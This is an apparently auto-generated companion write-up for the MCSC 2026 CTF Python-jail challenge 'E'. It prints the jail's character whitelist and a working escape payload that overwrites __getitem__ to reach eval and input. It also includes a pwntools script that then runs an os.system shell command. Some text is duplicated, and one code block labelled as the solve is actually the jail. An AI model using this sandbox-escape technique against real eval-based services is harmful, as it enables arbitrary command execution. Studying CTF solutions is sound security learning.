# E

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-8A676C3D1C577802`
> Repository: aymanbenayad/MCSC2026-CTF
> Original path: misc/EE/solve/README.md
> Source: https://github.com/aymanbenayad/MCSC2026-CTF/blob/5aa8c46c6475c32779b0983423874246b7aa6ff8/misc/EE/solve/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** MCSC 2026 CTF
**Difficulty:** 

## Description

Description: "" The file e.py was provided.

## Concept

Description: "" The file e.py was provided.

## Objective

Reproduce the documented solution for E and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Writeup
- Writeup (command 2)

## Tools

python, pwntools, file

## Phases

### analysis: Writeup

The equivalent of the jail is: This whitelist is pretty harsh, making all usual payloads impossible. The technique used for the intended solution is Attribute Overwriting via List Comprehension Iteration, which hijacks the getitem method to turn bracket access [] into functional calls like eval() and input() with this payload [[quit[help[[]]]]for[quit.class.getitem]in[[eval]]for[help.class.getitem]in[[input]]]. The full solve is:

```py
cmd = "".join([c for c in input("> ") if c in "._:][abcdefghijklmnopqrstuvwxyz"])
result = eval(cmd)
print(result)
```

### analysis: Writeup (command 2)

The equivalent of the jail is: This whitelist is pretty harsh, making all usual payloads impossible. The technique used for the intended solution is Attribute Overwriting via List Comprehension Iteration, which hijacks the getitem method to turn bracket access [] into functional calls like eval() and input() with this payload [[quit[help[[]]]]for[quit.class.getitem]in[[eval]]for[help.class.getitem]in[[input]]]. The full solve is:

```py
from pwn import *

def sanitize_input(raw_code):
    whitelist = "abcdefghijklmnopqrstuvwxyz:_.[]"
    sanitized_code = ""
    
    for char in raw_code:
        if char in whitelist:
            sanitized_code += char
    
    return sanitized_code

p = process(["python3", "e.py"])
payload = "[[quit[help[[]]]]for[quit.__class__.__getitem__]in[[eval]]for[help.__class__.__getitem__]in[[input]]]"

assert(payload==sanitize_input(payload))
p.sendline(payload.encode())

p.sendline(b"__import__('os').system('cat flag.txt')")

p.interactive()
```

## Source

- Repository: `aymanbenayad/MCSC2026-CTF`
- Path: `misc/EE/solve/README.md`
- Commit: `5aa8c46c6475c32779b0983423874246b7aa6ff8`
- URL: https://github.com/aymanbenayad/MCSC2026-CTF/blob/5aa8c46c6475c32779b0983423874246b7aa6ff8/misc/EE/solve/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
